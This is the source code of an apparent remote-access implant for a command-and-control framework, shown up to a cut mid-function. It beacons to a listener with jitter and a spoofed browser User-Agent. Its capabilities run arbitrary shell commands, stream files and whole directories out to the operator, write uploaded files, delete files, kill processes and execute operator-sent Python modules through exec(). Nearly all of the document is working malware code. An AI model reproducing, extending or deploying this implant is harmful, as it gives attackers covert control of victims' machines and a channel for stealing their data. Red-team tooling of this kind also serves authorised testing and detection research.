import ctypes
import email
import getpass
import json
import locale
import logging  # DEBUG
import os
import platform
import random
import shutil
import signal
import socket
import stat
import subprocess
import sys
import time
import urllib.error
import urllib.request
import uuid
import zlib
from datetime import datetime, timezone
from email import policy

REMOTE_HOST = "127.0.0.1"
REMOTE_PORT = 1337
SLEEP_TIME = 1.0
SLEEP_TIME_JITTER = 0.5
TASKS_URL_PATHS = ["/tasks"]
RESULTS_URL_PATHS = ["/results"]
REGISTRATION_URL_PATHS = ["/register"]
EXTRA_HEADERS = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:146.0)"}
AGENT_TYPE = "eula_multi"


def ping_capability(context):
    context.connection.post_task_message_to_listener(
        task_id=context.task_id,
        success=True,
    )
    for _ in range(context.arguments["iterations"]):
        ping = context.connection.get_task_input_message_from_listener(
            expected_task_id=context.task_id,
        )
        if "sequence" not in ping.data:
            context.connection.post_task_message_to_listener(
                task_id=context.task_id,
                success=False,
                message="Received ping input without a sequence number.",
            )
            return
        try:
            context.connection.post_task_message_to_listener(
                task_id=context.task_id,
                success=True,
                data={"sequence": ping.data["sequence"]},
            )
        except urllib.error.HTTPError as exc:
            if exc.code == 401:
                raise
            continue


def sleep_capability(context):
    duration = context.arguments["duration"]
    context.connection.post_task_message_to_listener(
        task_id=context.task_id,
        success=True,
        message=f"Agent is sleeping for {duration} seconds...",
    )
    time.sleep(duration)


def disconnect_capability(context):
    duration = context.arguments["duration"]
    context.connection.post_task_message_to_listener(
        task_id=context.task_id,
        success=True,
        message=(
            f"Agent is disconnecting and waiting {duration} second(s) "
            "before attempting to reconnect..."
        ),
    )
    time.sleep(duration)
    return True  # Signal to disconnect


def kill_capability(context):
    context.connection.post_task_message_to_listener(
        task_id=context.task_id,
        success=True,
        message="Agent is killing itself...",
    )
    sys.exit(0)


def delay_capability(context):
    duration = context.arguments["duration"]
    jitter = context.arguments["jitter"]
    context.connection.post_task_message_to_listener(
        task_id=context.task_id,
        success=True,
        message=(
            f"Agent is updating delay to '{duration}' second(s) with a "
            f"jitter of '{jitter}'"
        ),
    )
    context.connection.sleep_time = duration
    context.connection.sleep_time_jitter = jitter


def shell_capability(context):
    command = context.arguments["command"]
    timeout = context.arguments["timeout"]
    blind = context.arguments["blind"]
    shell = context.arguments["shell"]

    if shell and not os.path.exists(shell):
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=False,
            message=(
                f"Failed to execute command '{command}'. The provided shell binary "
                "file path does not exist."
            ),
        )
        return

    if platform.system() == "Windows" and shell is None:
        if os.path.exists(
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        ):
            shell = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
        else:
            shell = "C:\\Windows\\System32\\cmd.exe"

    if blind:
        try:
            subprocess.Popen(
                command,
                shell=True,
                executable=shell,
            )
        except OSError as exc:
            context.connection.post_task_message_to_listener(
                task_id=context.task_id,
                success=False,
                message=f"Failed to execute command '{command}'. {exc}",
            )
            return
        output = f"Executed command '{command}' blind."
    else:
        try:
            output = subprocess.run(  # noqa: UP022
                command,
                shell=True,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                timeout=timeout,
                executable=shell,
            )
        except subprocess.TimeoutExpired:
            context.connection.post_task_message_to_listener(
                task_id=context.task_id,
                success=False,
                message=(
                    f"Failed to execute command '{command}'. Command timed out "
                    f"after {timeout} second(s)."
                ),
            )
            return
        except OSError as exc:
            context.connection.post_task_message_to_listener(
                task_id=context.task_id,
                success=False,
                message=f"Failed to execute command '{command}'. {exc}",
            )
            return

        output = (output.stdout + output.stderr).decode("utf-8", errors="ignore")

    context.connection.post_task_message_to_listener(
        task_id=context.task_id,
        success=True,
        message=output,
    )


def download_capability(context):
    source = context.arguments["source"]
    recursive = context.arguments["recursive"]
    chunk_size = context.arguments["chunk_size"]
    ignore_empty_dirs = context.arguments["ignore_empty_dirs"]
    compression_level = context.arguments["compression_level"]
    expand = context.arguments["expand"]
    ack_window = context.arguments.get("ack_window", 8)
    chunks_since_ack = 0

    if expand:
        source = os.path.expandvars(source)

    if not os.path.exists(source):
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=False,
            message=f"Failed to start download. Path '{source}' does not exist.",
        )
        return

    def send_file(file_path, relative_path=None):
        nonlocal chunks_since_ack
        try:
            with open(file_path, mode="rb") as file:
                file_size = os.fstat(file.fileno()).st_size
                context.connection.post_task_message_to_listener(
                    task_id=context.task_id,
                    success=True,
                    data={
                        "type": "file",
                        # Exclude the base dir within the relative path
                        "path": relative_path.replace(os.sep, "/")
                        if relative_path
                        else os.path.basename(os.path.abspath(file_path)),
                        "size": file_size,
                    },
                )
                while True:
                    chunk = file.read(chunk_size)
                    if not chunk:
                        break
                    chunk = zlib.compress(chunk, level=compression_level)
                    context.connection.post_task_message_to_listener(
                        task_id=context.task_id,
                        success=True,
                        data={
                            "type": "chunk",
                        },
                        payload=chunk,
                    )
                    chunks_since_ack += 1
                    if ack_window > 0 and chunks_since_ack >= ack_window:
                        ack = context.connection.get_task_input_message_from_listener(
                            expected_task_id=context.task_id,
                        )
                        if ack.data.get("type") != "ack":
                            return False
                        chunks_since_ack = 0
            context.connection.post_task_message_to_listener(
                task_id=context.task_id,
                success=True,
                data={
                    "type": "end_of_file",
                },
            )
            return True
        except OSError as exc:
            context.connection.post_task_message_to_listener(
                task_id=context.task_id,
                success=False,
                message=f"Failed to read file '{file_path}': {exc}",
            )
            return False

    def send_directory(directory_path):
        def has_files(path):
            def _raise_error(exc):
                raise exc

            for _, _, walk_files in os.walk(path, onerror=_raise_error):
                if walk_files:
                    return True
            return False

        dir_name = os.path.basename(os.path.abspath(directory_path)) or directory_path
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=True,
            data={"type": "directory", "path": dir_name},
        )
        for root, dirs, files in os.walk(directory_path):
            if recursive:
                kept_dirs = []
                for directory in dirs:
                    dir_path = os.path.join(root, directory)
                    if ignore_empty_dirs:
                        try:
                            if not has_files(dir_path):
                                continue
                        except OSError as exc:
                            context.connection.post_task_message_to_listener(
                                task_id=context.task_id,
                                success=False,
                                message=(
                                    f"Failed to inspect directory '{dir_path}': {exc}"
                                ),
                            )
                            return False
                    kept_dirs.append(directory)
                    context.connection.post_task_message_to_listener(
                        task_id=context.task_id,
                        success=True,
                        data={
                            "type": "directory",
                            # Exclude the base dir within the relative path
                            "path": os.path.relpath(dir_path, directory_path).replace(
                                os.sep, "/"
                            ),
                        },
                    )
                dirs[:] = kept_dirs
            for file in files:
                file_path = os.path.join(root, file)
                relative_path = os.path.relpath(file_path, directory_path)
                if not send_file(file_path=file_path, relative_path=relative_path):
                    return False
            if not recursive:
                break
        return True

    if os.path.isfile(source):
        transfer_succeeded = send_file(file_path=source)
    elif os.path.isdir(source):
        transfer_succeeded = send_directory(directory_path=source)
    else:
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=False,
            message=f"Failed to start download. Path '{source}' is not a file or directory.",
        )
        return

    if transfer_succeeded:
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=True,
            data={"type": "end_of_transfer"},
        )


def upload_capability(context):
    destination = context.arguments["destination"]
    expand = context.arguments["expand"]
    overwrite = context.arguments["overwrite"]
    ack_window = context.arguments.get("ack_window", 8)
    chunks_since_ack = 0

    if expand:
        destination = os.path.expandvars(destination)

    if os.path.exists(destination) and not overwrite:
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=False,
            message=f"Failed to start upload. Path '{destination}' already exists.",
        )
        return

    context.connection.post_task_message_to_listener(
        task_id=context.task_id,
        success=True,
    )

    current_file_handle = None
    try:
        header = context.connection.get_task_input_message_from_listener(
            expected_task_id=context.task_id,
        )
        header_type = header.data.get("type")
        if header_type == "abort":
            return
        if header_type not in ("file", "directory"):
            context.connection.post_task_message_to_listener(
                task_id=context.task_id,
                success=False,
                message=f"Unexpected upload header type: {header_type}",
            )
            return

        is_dir = header_type == "directory"

        if is_dir:
            # Ensure root destination exists if it's meant to be a directory upload
            try:
                os.makedirs(destination, exist_ok=True)
            except OSError as exc:
                context.connection.post_task_message_to_listener(
                    task_id=context.task_id,
                    success=False,
                    message=f"Failed to create directory '{destination}': {exc}",
                )
                return
        else:
            # For a single file the header is also the file announcement.
            relative_path = header.data["path"].replace("/", os.sep)
            if os.path.isdir(destination):
                current_file_path = os.path.join(destination, relative_path)
            else:
                current_file_path = destination
            parent_dir = os.path.dirname(current_file_path)
            try:
                if parent_dir:
                    os.makedirs(parent_dir, exist_ok=True)
                current_file_handle = open(current_file_path, "wb")
            except OSError as exc:
                context.connection.post_task_message_to_listener(
                    task_id=context.task_id,
                    success=False,
                    message=f"Failed to open '{current_file_path}' for writing: {exc}",
                )
                return

        while True:
            response = context.connection.get_task_input_message_from_listener(
                expected_task_id=context.task_id,
            )

            msg_type = response.data.get("type")

            if msg_type == "abort":
                return
            elif msg_type == "file":
                if not is_dir:
                    context.connection.post_task_message_to_listener(
                        task_id=context.task_id,
                        success=False,
                        message="Received a file entry during a single-file upload.",
                    )
                    return

                if current_file_handle:
                    current_file_handle.close()
                    current_file_handle = None

                relative_path = response.data["path"].replace("/", os.sep)
                current_file_path = os.path.join(destination, relative_path)

                # Ensure the parent directory for the incoming file exists
                parent_dir = os.path.dirname(current_file_path)
                try:
                    if parent_dir:
                        os.makedirs(parent_dir, exist_ok=True)
                    current_file_handle = open(current_file_path, "wb")
                except OSError as exc:
                    context.connection.post_task_message_to_listener(
                        task_id=context.task_id,
                        success=False,
                        message=f"Failed to open '{current_file_path}' for writing: {exc}",
                    )
                    return
            elif msg_type == "chunk":
                if response.payload is None:
                    context.connection.post_task_message_to_listener(
                        task_id=context.task_id,
                        success=False,
                        message="Received upload chunk without a binary payload.",
                    )
                    return
                try:
                    # Decode and write the chunk
                    chunk = zlib.decompress(response.payload)
                except zlib.error as exc:
                    context.connection.post_task_message_to_listener(
                        task_id=context.task_id,
                        success=False,
                        message=f"Failed to decompress file chunk: {exc}",
                    )
                    return
                try:
                    if current_file_handle:
                        current_file_handle.write(chunk)
                except OSError as exc:
                    context.connection.post_task_message_to_listener(
                        task_id=context.task_id,
                        success=False,
                        message=f"Failed to write file chunk: {exc}",
                    )
                    return
                chunks_since_ack += 1
                if ack_window > 0 and chunks_since_ack >= ack_window:
                    context.connection.post_task_message_to_listener(
                        task_id=context.task_id,
                        success=True,
                        data={"type": "ack"},
                    )
                    chunks_since_ack = 0
            elif msg_type == "directory":
                if not is_dir:
                    context.connection.post_task_message_to_listener(
                        task_id=context.task_id,
                        success=False,
                        message="Received a directory entry during a single-file upload.",
                    )
                    return
                # Reconstruct and create empty/nested directories
                dir_path = os.path.join(
                    destination, response.data["path"].replace("/", os.sep)
                )
                try:
                    os.makedirs(dir_path, exist_ok=True)
                except OSError as exc:
                    context.connection.post_task_message_to_listener(
                        task_id=context.task_id,
                        success=False,
                        message=f"Failed to create directory '{dir_path}': {exc}",
                    )
                    return
            elif msg_type == "end_of_file":
                if current_file_handle:
                    current_file_handle.close()
                    current_file_handle = None
            elif msg_type == "end_of_transfer":
                if current_file_handle:
                    current_file_handle.close()
                    current_file_handle = None
                context.connection.post_task_message_to_listener(
                    task_id=context.task_id,
                    success=True,
                )
                break
            else:
                context.connection.post_task_message_to_listener(
                    task_id=context.task_id,
                    success=False,
                    message=f"Unknown message type received during upload: {msg_type}",
                )
                break
    finally:
        if current_file_handle:
            current_file_handle.close()


def open_capability(context):
    path = context.arguments["path"]
    if sys.platform == "win32":
        try:
            os.startfile(path)
        except OSError as exc:
            context.connection.post_task_message_to_listener(
                task_id=context.task_id,
                success=False,
                message=f"Failed to open file '{path}': {exc}",
            )
            return
    else:
        cmd = ["open", path] if sys.platform == "darwin" else ["xdg-open", path]
        try:
            subprocess.Popen(
                cmd,
                stdin=subprocess.DEVNULL,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
        except OSError as exc:
            context.connection.post_task_message_to_listener(
                task_id=context.task_id,
                success=False,
                message=f"Failed to open file '{path}': {exc}",
            )
            return

    context.connection.post_task_message_to_listener(
        task_id=context.task_id,
        success=True,
        message=f"Opened '{path}'.",
    )


def cd_capability(context):
    path = context.arguments["path"]
    if context.arguments["expand"]:
        path = os.path.expandvars(path)

    try:
        os.chdir(path)
    except OSError as exc:
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=False,
            message=f"Failed to change directory to '{path}'. {exc}",
        )
        return

    context.connection.post_task_message_to_listener(
        task_id=context.task_id,
        success=True,
        message=f"Changed directory to: {path}",
    )


def pwd_capability(context):
    try:
        cwd = os.getcwd()
    except OSError as exc:
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=False,
            message=f"Failed to get current working directory. {exc}",
        )
        return

    context.connection.post_task_message_to_listener(
        task_id=context.task_id,
        success=True,
        message=cwd,
    )


def ls_capability(context):
    path = context.arguments["path"]
    expand = context.arguments["expand"]

    if expand:
        path = os.path.expandvars(path)

    try:
        entries = []
        with os.scandir(path) as dir_entry_iter:
            for entry in dir_entry_iter:
                try:
                    st = entry.stat(follow_symlinks=False)
                except OSError:
                    continue
                try:
                    mod_time = datetime.fromtimestamp(
                        st.st_mtime,
                        tz=timezone.utc,  # noqa: UP017 (the agent supports Python 3.6+)
                    ).isoformat()
                except OSError, OverflowError, ValueError:
                    mod_time = datetime.fromtimestamp(
                        0,
                        tz=timezone.utc,  # noqa: UP017 (the agent supports Python 3.6+)
                    ).isoformat()
                entries.append(
                    {
                        "name": entry.name,
                        "is_dir": entry.is_dir(follow_symlinks=False),
                        "is_symlink": entry.is_symlink(),
                        "size": st.st_size,
                        "mod_time": mod_time,
                        "mode": stat.filemode(st.st_mode),
                    }
                )
    except OSError as exc:
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=False,
            message=f"Failed to list directory for '{path}'. {exc}",
        )
        return

    context.connection.post_task_message_to_listener(
        task_id=context.task_id,
        success=True,
        message=f"Successfully listed directory '{path}'",
        data={"entries": entries},
    )


def cat_capability(context):
    path = context.arguments["path"]

    try:
        with open(path, encoding="utf-8") as file:
            content = file.read()
    except (OSError, UnicodeDecodeError) as exc:
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=False,
            message=f"Failed to read file '{path}'. {exc}.",
        )
        return

    context.connection.post_task_message_to_listener(
        task_id=context.task_id, success=True, message=content
    )


def rm_capability(context):
    path = context.arguments["path"]
    recursive = context.arguments["recursive"]
    expand = context.arguments["expand"]

    if expand:
        path = os.path.expandvars(path)

    try:
        is_junction = getattr(os.path, "isjunction", lambda p: False)(path)
        if is_junction:
            os.rmdir(path)
        elif os.path.isdir(path) and not os.path.islink(path):
            if recursive:
                shutil.rmtree(path)
            else:
                os.rmdir(path)
        else:
            os.remove(path)
    except OSError as exc:
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=False,
            message=f"Failed to remove '{path}'. {exc}.",
        )
        return

    context.connection.post_task_message_to_listener(
        task_id=context.task_id,
        success=True,
        message=f"Successfully removed '{path}'.",
    )


def mv_capability(context):
    source = context.arguments["source"]
    destination = context.arguments["destination"]
    expand = context.arguments["expand"]

    if expand:
        source = os.path.expandvars(source)
        destination = os.path.expandvars(destination)

    try:
        shutil.move(source, destination)
    except (OSError, shutil.Error) as exc:
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=False,
            message=f"Failed to move '{source}' to '{destination}'. {exc}.",
        )
        return

    context.connection.post_task_message_to_listener(
        task_id=context.task_id,
        success=True,
        message=f"Successfully moved '{source}' to '{destination}'.",
    )


def cp_capability(context):
    source = context.arguments["source"]
    destination = context.arguments["destination"]
    recursive = context.arguments["recursive"]
    expand = context.arguments["expand"]
    overwrite = context.arguments["overwrite"]

    if expand:
        source = os.path.expandvars(source)
        destination = os.path.expandvars(destination)

    if os.path.exists(destination) and not overwrite:
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=False,
            message=(
                f"Failed to copy '{source}' to '{destination}'. Destination path "
                f"already exists and overwrite option is not set."
            ),
        )
        return

    try:
        if os.path.isdir(source):
            if recursive:
                src_real = os.path.realpath(source)
                dst_real = os.path.realpath(destination)
                try:
                    common = os.path.commonpath([src_real, dst_real])
                except ValueError:
                    common = None
                if common == src_real or common == dst_real:
                    context.connection.post_task_message_to_listener(
                        task_id=context.task_id,
                        success=False,
                        message=(
                            f"Failed to copy '{source}' to '{destination}'. "
                            "Source and destination directories overlap."
                        ),
                    )
                    return
                if os.path.lexists(destination):
                    if os.path.isdir(destination) and not os.path.islink(destination):
                        shutil.rmtree(destination)
                    else:
                        os.remove(destination)
                shutil.copytree(source, destination)
            else:
                context.connection.post_task_message_to_listener(
                    task_id=context.task_id,
                    success=False,
                    message=(
                        f"Failed to copy '{source}' to '{destination}'. Source path to "
                        "be copied is a directory but the recursive option was not "
                        "set."
                    ),
                )
                return
        else:
            shutil.copy2(source, destination)
    except (OSError, shutil.Error) as exc:
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=False,
            message=f"Failed to copy '{source}' to '{destination}'. {exc}",
        )
        return

    context.connection.post_task_message_to_listener(
        task_id=context.task_id,
        success=True,
        message=f"Copied '{source}' to '{destination}'.",
    )


def _list_processes_linux():
    processes = []
    for entry in os.listdir("/proc"):
        if not entry.isdecimal():
            continue
        try:
            with open(
                os.path.join("/proc", entry, "stat"),
                encoding="utf-8",
                errors="replace",
            ) as stat_file:
                proc_stat = stat_file.read()
        except OSError:
            continue  # exited while iterating, or hidden from us
        # Format: pid (name) state ppid ...  The name may itself contain ")".
        head, sep, tail = proc_stat.rpartition(")")
        if not sep:
            continue
        fields = tail.split()
        if len(fields) < 2:
            continue
        try:
            ppid = int(fields[1])
        except ValueError:
            continue
        processes.append(
            {
                "pid": int(entry),
                "ppid": ppid,
                "name": head.partition("(")[2],
            }
        )
    return processes


def _list_processes_macos():
    class ShortInfo(ctypes.Structure):  # struct proc_bsdshortinfo
        _fields_ = [
            ("pid", ctypes.c_uint32),
            ("ppid", ctypes.c_uint32),
            ("pgid", ctypes.c_uint32),
            ("status", ctypes.c_uint32),
            ("comm", ctypes.c_char * 16),
            ("rest", ctypes.c_uint32 * 8),
        ]

    proc_pidt_shortbsdinfo = 13
    lib = ctypes.CDLL("/usr/lib/libproc.dylib", use_errno=True)
    lib.proc_listallpids.argtypes = [ctypes.c_void_p, ctypes.c_int]
    lib.proc_listallpids.restype = ctypes.c_int
    lib.proc_pidinfo.argtypes = [
        ctypes.c_int,
        ctypes.c_int,
        ctypes.c_uint64,
        ctypes.c_void_p,
        ctypes.c_int,
    ]
    lib.proc_pidinfo.restype = ctypes.c_int

    initial_count = lib.proc_listallpids(None, 0)
    if initial_count < 0:
        raise OSError(ctypes.get_errno(), "proc_listallpids failed")

    capacity = initial_count + 64  # room for new arrivals
    pids = (ctypes.c_int * capacity)()
    count = lib.proc_listallpids(pids, ctypes.sizeof(pids))
    if count <= 0:
        raise OSError(ctypes.get_errno(), "proc_listallpids failed")

    processes = []
    size = ctypes.sizeof(ShortInfo)
    for pid in pids[:count]:
        info = ShortInfo()
        if (
            lib.proc_pidinfo(pid, proc_pidt_shortbsdinfo, 0, ctypes.byref(info), size)
            == size
        ):
            processes.append(
                {
                    "pid": pid,
                    "ppid": info.ppid,
                    "name": info.comm.decode("utf-8", errors="replace"),
                }
            )
    return processes


def _list_processes_windows():
    from ctypes import wintypes

    class Entry(ctypes.Structure):  # PROCESSENTRY32W
        _fields_ = [
            ("dwSize", wintypes.DWORD),
            ("cntUsage", wintypes.DWORD),
            ("th32ProcessID", wintypes.DWORD),
            ("th32DefaultHeapID", ctypes.c_size_t),
            ("th32ModuleID", wintypes.DWORD),
            ("cntThreads", wintypes.DWORD),
            ("th32ParentProcessID", wintypes.DWORD),
            ("pcPriClassBase", wintypes.LONG),
            ("dwFlags", wintypes.DWORD),
            ("szExeFile", wintypes.WCHAR * 260),
        ]

    th32cs_snapprocess = 0x2
    k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    k32.CreateToolhelp32Snapshot.argtypes = [wintypes.DWORD, wintypes.DWORD]
    k32.CreateToolhelp32Snapshot.restype = wintypes.HANDLE
    for fn in (k32.Process32FirstW, k32.Process32NextW):
        fn.argtypes = [wintypes.HANDLE, ctypes.POINTER(Entry)]
        fn.restype = wintypes.BOOL
    k32.CloseHandle.argtypes = [wintypes.HANDLE]
    k32.CloseHandle.restype = wintypes.BOOL

    snapshot = k32.CreateToolhelp32Snapshot(th32cs_snapprocess, 0)
    if not snapshot or snapshot == ctypes.c_void_p(-1).value:
        raise ctypes.WinError(ctypes.get_last_error())
    processes = []
    try:
        entry = Entry(dwSize=ctypes.sizeof(Entry))
        ok = k32.Process32FirstW(snapshot, ctypes.byref(entry))
        while ok:
            processes.append(
                {
                    "pid": entry.th32ProcessID,
                    "ppid": entry.th32ParentProcessID,
                    "name": entry.szExeFile,
                }
            )
            ok = k32.Process32NextW(snapshot, ctypes.byref(entry))
    finally:
        k32.CloseHandle(snapshot)
    return processes


def _list_processes():
    if sys.platform.startswith("linux"):
        return _list_processes_linux()
    elif sys.platform == "darwin":
        return _list_processes_macos()
    elif sys.platform == "win32":
        return _list_processes_windows()
    raise NotImplementedError(f"unsupported platform: {sys.platform}")


def ps_capability(context):
    try:
        processes = _list_processes()
    except (OSError, NotImplementedError) as exc:
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=False,
            message=f"Failed to list processes. {exc}",
        )
        return

    processes.sort(key=lambda proc: proc["pid"])
    context.connection.post_task_message_to_listener(
        task_id=context.task_id,
        success=True,
        message=f"Listed {len(processes)} process(es).",
        data={"processes": processes},
    )


def _kill_process_windows(pid):
    from ctypes import wintypes

    if pid > 0xFFFFFFFF:
        raise OSError(f"PID {pid} is out of range for Windows.")

    process_terminate = 0x0001
    k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    k32.OpenProcess.argtypes = [wintypes.DWORD, wintypes.BOOL, wintypes.DWORD]
    k32.OpenProcess.restype = wintypes.HANDLE
    k32.TerminateProcess.argtypes = [wintypes.HANDLE, wintypes.UINT]
    k32.TerminateProcess.restype = wintypes.BOOL
    k32.CloseHandle.argtypes = [wintypes.HANDLE]
    k32.CloseHandle.restype = wintypes.BOOL

    handle = k32.OpenProcess(process_terminate, False, pid)
    if not handle:
        raise ctypes.WinError(ctypes.get_last_error())
    try:
        if not k32.TerminateProcess(handle, 1):
            raise ctypes.WinError(ctypes.get_last_error())
    finally:
        k32.CloseHandle(handle)


def pkill_capability(context):
    pids = context.arguments.get("pids") or []
    name = context.arguments.get("name")
    force = context.arguments["force"]

    if not isinstance(pids, list) or any(
        not isinstance(pid, int) or isinstance(pid, bool) or pid <= 0 for pid in pids
    ):
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=False,
            message=(
                f"Failed to terminate processes. All PIDs must be positive integers: {pids}"
            ),
        )
        return

    if not pids and not name:
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=False,
            message=(
                "Failed to terminate processes. At least one of 'pids' or 'name' "
                "must be provided."
            ),
        )
        return

    target_pids = []
    seen_pids = set()
    for pid in pids:
        if pid not in seen_pids:
            seen_pids.add(pid)
            target_pids.append(pid)

    if name:
        try:
            running_processes = _list_processes()
        except (OSError, NotImplementedError) as exc:
            context.connection.post_task_message_to_listener(
                task_id=context.task_id,
                success=False,
                message=f"Failed to list processes for name match '{name}'. {exc}",
            )
            return

        needle = name.lower()
        self_pid = os.getpid()
        for proc in sorted(running_processes, key=lambda item: item["pid"]):
            proc_pid = proc["pid"]
            if (
                proc_pid > 0
                and proc_pid != self_pid
                and needle in proc["name"].lower()
                and proc_pid not in seen_pids
            ):
                seen_pids.add(proc_pid)
                target_pids.append(proc_pid)

    if not target_pids:
        context.connection.post_task_message_to_listener(
            task_id=context.task_id,
            success=False,
            message=f"No running processes matched '{name}'.",
            data={"killed": [], "failed": []},
        )
        return

    killed = []
    failed = []
    sig_name = "SIGKILL" if force else "SIGTERM"
    for pid in target_pids:
        try:
            if sys.platform == "win32":
                _kill_process_windows(pid)
            else:
                sig = signal.SIGKILL if force else signal.SIGTERM
                os.kill(pid, sig)
            killed.append(pid)
        except (OSError, OverflowError) as exc:
            failed.append({"pid": pid, "error": str(exc)})

    action_prefix = "Terminated" if sys.platform == "win32" else f"Sent {sig_name} to"
    parts = []
    if killed:
        pid_list = ", ".join(str(pid) for pid in killed)
        parts.append(f"{action_prefix} {len(killed)} process(es): {pid_list}.")
    if failed:
        failure_details = "; ".join(
            f"{entry['pid']} ({entry['error']})" for entry in failed
        )
        parts.append(
            f"Failed to terminate {len(failed)} process(es): {failure_details}."
        )

    context.connection.post_task_message_to_listener(
        task_id=context.task_id,
        success=not failed,
        message=" ".join(parts),
        data={"killed": killed, "failed": failed},
    )


def sleep_random(sleep_time, sleep_time_jitter):
    jitter_range = sleep_time * sleep_time_jitter
    random_jitter = random.uniform(-jitter_range, jitter_range)
    time_to_sleep = sleep_time + random_jitter
    if time_to_sleep < 0:
        time_to_sleep = 0
    time.sleep(time_to_sleep)


class TaskLaunchMessage:
    def __init__(self, task_id, command, arguments, data, payload):
        self.task_id = task_id
        self.command = command
        self.arguments = arguments
        self.data = data
        self.payload = payload


class TaskInputMessage:
    def __init__(self, task_id, data, payload):
        self.task_id = task_id
        self.data = data
        self.payload = payload


class TaskPreemptedError(Exception):
    def __init__(self, task_launch_message):
        super().__init__(
            f"Task preempted by incoming launch message {task_launch_message.task_id}"
        )
        self.task_launch_message = task_launch_message


class CapabilityContext:
    def __init__(self, task_launch_message, connection):
        self.task_id = task_launch_message.task_id
        self.command = task_launch_message.command
        self.arguments = task_launch_message.arguments
        self.data = task_launch_message.data
        self.connection = connection


class ModuleLoader:
    def __init__(self):
        self._loaded_modules = {}

    def load_module(self, module_name, module_source_code):
        if module_name in self._loaded_modules:
            return {
                "success": False,
                "message": (
                    f"Failed to load module. Module '{module_name}' is already loaded."
                ),
                "data": {},
            }

        try:
            module_namespace = {}
            exec(module_source_code, module_namespace)
        except Exception as exc:
            return {
                "success": False,
                "message": f"Failed to load module. {exc}",
                "data": {},
            }

        try:
            self._loaded_modules[module_name] = module_namespace["Module"]()
        except KeyError:
            return {
                "success": False,
                "message": "Failed to load module. Module class not found in module",
                "data": {},
            }

        return {
            "success": True,
            "message": f"Loaded module '{module_name}'.",
            "data": {},
        }

    def unload_module(self, module_name: str):
        if module_name in self._loaded_modules:
            del self._loaded_modules[module_name]
            return {
                "success": True,
                "message": f"Unloaded module '{module_name}'.",
                "data": {},
            }
        else:
            return {
                "success": False,
                "message": (
                    f"Failed to unload module. Module '{module_name}' is not currently "
                    "loaded."
                ),
                "data": {},
            }

    def reload_module(self, module_name, module_source_code):
        if module_name not in self._loaded_modules:
            return {
                "success": False,
                "message": (
                    f"Failed to reload module. Module '{module_name}' is not currently "
                    "loaded."
                ),
                "data": {},
            }

        try:
            module_namespace = {}
            exec(module_source_code, module_namespace)
        except Exception as exc:
            return {
                "success": False,
                "message": f"Failed to reload module. {exc}",
                "data": {},
            }

        try:
            self._loaded_modules[module_name] = module_namespace["Module"]()
        except KeyError:
            return {
                "success": False,
                "message": "Failed to reload module. Module class not found in module",
                "data": {},
            }

        return {
            "success": True,
            "message": f"Reloaded module '{module_name}'.",
            "data": {},
        }

    def run_module(self, module_name, context):
        self._loaded_modules[module_name].run_module(context=context)

    def get_loaded_module_names(self):
        return list(self._loaded_modules.keys())


class Connection:
    def __init__(
        self,
        remote_host,
        remote_port,
        sleep_time,
        sleep_time_jitter,
        tasks_url_paths,
        results_url_paths,
        registration_url_paths,
    ):
        self.remote_host = remote_host
        self.remote_port = remote_port
        self.sleep_time = sleep_time
        self.sleep_time_jitter = sleep_time_jitter
        self.tasks_url_paths = tasks_url_paths
        self.results_url_paths = results_url_paths
        self.registration_url_paths = registration_url_paths

        host = (
            f"[{self.remote_host}]"
            if ":" in self.remote_host and not self.remote_host.startswith("[")
            else self.remote_host
        )
        self._listener_base_url = f"http://{host}:{self.remote_port}"
        self._agent_id = None

    def register_with_listener(self, agent_data):
        register_request = urllib.request.Request(
            f"{self._listener_base_url}{random.choice(self.registration_url_paths)}",
            data=json.dumps(agent_data).encode(),
            method="POST",
            headers=EXTRA_HEADERS,
        )
        with urllib.request.urlopen(register_request, timeout=30) as agent_id_response:
            agent_id = json.loads(agent_id_response.read().decode())["agent_id"]
        self._agent_id = agent_id
        return agent_id

    def _get_task_message_from_listener(self):
        if self._agent_id is None:
            raise RuntimeError("Agent not registered with listener")

        while True:
            get_task_message_request = urllib.request.Request(
                f"{self._listener_base_url}{random.choice(self.tasks_url_paths)}",
                headers={**EXTRA_HEADERS, "Cookie": self._agent_id},
            )
            with urllib.request.urlopen(get_task_message_request, timeout=30) as resp:
                if resp.status != 200:
                    sleep_random(self.sleep_time, self.sleep_time_jitter)
                    continue

                body = resp.read()
                content_type = (
                    resp.headers.get_content_type()
                )  # 'application/json' or 'multipart/mixed'

                if content_type == "application/json":
                    task_message_json = json.loads(body)
                    payload = None
                elif content_type.startswith("multipart/"):
                    # body alone has no headers, so prepend the Content-Type line
                    # (with boundary) that the email parser needs to split parts
                    header = (
                        f"Content-Type: {resp.headers['Content-Type']}\r\n\r\n".encode(
                            "ascii"
                        )
                    )
                    msg = email.message_from_bytes(header + body, policy=policy.default)

                    task_message_json = None
                    payload = None
                    for part in msg.iter_parts():
                        name = part.get_param("name", header="Content-Disposition")
                        if name == "json":
                            task_message_json = json.loads(
                                part.get_payload(decode=True)
                            )
                        elif name == "payload":
                            payload = part.get_payload(decode=True)
                        else:
                            raise RuntimeError(f"Unexpected part name: {name}")
